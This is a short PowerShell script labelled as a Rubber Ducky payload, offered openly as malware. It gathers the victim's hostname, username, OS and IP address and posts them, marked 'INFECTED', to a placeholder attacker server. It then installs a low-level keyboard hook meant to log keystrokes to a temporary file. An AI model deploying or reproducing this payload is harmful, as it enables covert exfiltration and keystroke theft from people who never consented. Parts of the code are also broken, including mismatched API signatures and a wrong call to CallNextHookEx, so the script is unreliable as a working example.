# ===== Rubber Ducky Payload =====
# Reports system info back to the VPS

# Gather system info
$hostname = $env:COMPUTERNAME
$username = $env:USERNAME
$os = (Get-WmiObject Win32_OperatingSystem).Caption
$ip = (Get-NetIPAddress | Where-Object AddressFamily -eq 'IPv4' | Select-Object -First 1).IPAddress
$time = Get-Date -Format "yyyy-MM-dd HH:mm:ss"

# Report to VPS
$body = "HOSTNAME=$hostname`nUSER=$username`nOS=$os`nIP=$ip`nTIME=$time`nSTATUS=INFECTED"
try {
    Invoke-WebRequest -Uri "http://YOUR_VPS_URL/report" -Method POST -Body $body
    Write-Host "Report sent"
} catch {
    Write-Host "Report failed: $_"
}

# Keylogger
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class KeyLogger {
    [DllImport("user32.dll")]
    public static extern bool SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);
    [DllImport("user32.dll")]
    public static extern bool UnhookWindowsHookEx(IntPtr hhk);
    [DllImport("user32.dll")]
    public static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetModuleHandle(string lpModuleName);
    public delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);
}
"@

$hook = [KeyLogger]::SetWindowsHookEx(13, [KeyLogger+LowLevelKeyboardProc]{
    param($nCode, $wParam, $lParam)
    if ($nCode -ge 0) {
        $key = [KeyLogger]::CallNextHookEx(0, $wParam, $lParam)
        $logFile = "C:\Users\$($env:USERNAME)\AppData\Local\Temp\keys.log"
        Add-Content $logFile -Value "$([char][BitConverter]::ToChar($lParam,0))"
    }
    return [KeyLogger]::CallNextHookEx(0, $wParam, $lParam)
}, [KeyLogger]::GetModuleHandle("kernel32.dll"), 0)

Write-Host "Keylogger started"